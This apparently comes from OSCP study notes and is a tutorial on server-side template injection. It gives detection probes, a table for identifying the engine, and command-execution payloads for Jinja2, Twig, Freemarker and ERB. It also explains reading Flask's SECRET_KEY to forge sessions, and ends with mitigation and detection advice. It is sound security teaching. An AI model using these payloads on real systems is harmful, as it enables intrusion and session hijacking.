---
lang: en
title: "SSTI: when the template calculates"
date: 2026-12-27 13:20:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, ssti, jinja2]
description: "A multiplication proves the flaw, a second one names the engine. Then go from the template to the system."
---

## When to use this

When your text comes back inside a page, an email or a PDF **after processing**: a name in a greeting, a message template that can be edited, an error page. If a test for [XSS](/posts/xss-context-first/) works, also try this one.

## Quick commands

{% raw %}
```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
```
{% endraw %}

If `49` appears in place of one of these lines, the server has done the calculation.

## How it works

A template engine replaces variables in a text. The flaw appears when your text is part of the **template** instead of being a **value**:

```python
render_template_string("Hello " + name)
```

### Naming the engine

The syntax that answers eliminates most candidates. For double braces, multiply a number by a **string**: Python repeats the string, PHP converts it.

{% raw %}
| Engine | Language | `{{7*'7'}}` | Next step |
|---|---|---|---|
| Jinja2 | Python | `7777777` | `{{config}}` |
| Twig | PHP | `49` | `{{_self}}` |
{% endraw %}

- `${ }` suggests Java (Freemarker, Thymeleaf) or JavaScript.
- `<%= %>` suggests Ruby (ERB) or JavaScript (EJS).

An error message caused by an incomplete tag often gives the name directly.

### From the template to the system

Jinja2 gives access to Python objects, and Python leads to the `os` module:

{% raw %}
```text
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```
{% endraw %}

Twig, if the `system` function is not disabled in PHP:

{% raw %}
```text
{{ ['id']|filter('system') }}
```
{% endraw %}

Freemarker, then ERB:

```text
${"freemarker.template.utility.Execute"?new()("id")}
<%= `id` %>
```

These lines depend on the version and settings. If one fails, look at what the engine exposes rather than trying a list.

### Before running a command

In Jinja2 with Flask, `config` shows the application's settings, including `SECRET_KEY`. This key signs session cookies: it is already enough to become another user.

## Common mistakes

- **Confusing it with JavaScript.** Angular and Vue also calculate double braces, in the **browser**. Look at the response with `curl`: if `49` is not there, it is not SSTI.
- **Forgetting where the text is displayed.** Entered in the profile, it may be calculated in an email.
- **Not encoding.** `#`, `%` and `+` change meaning in an address.
- **An automatic tool without knowing the rules.** Check what your assignment or platform allows.

## Detection and mitigation

- Never build a template with user text. Pass it as a variable:

{% raw %}
```python
render_template_string("Hello {{ name }}", name=name)
```
{% endraw %}

- If users must write templates, choose an engine without logic (Mustache), or a sandbox kept up to date, in an isolated process.
- Give the application a low-privilege account.
- Look for double braces, `__globals__` or `?new()` in requests, and for a shell started by the application.

## References

- [PortSwigger: server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [Jinja: sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/)
- [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html)
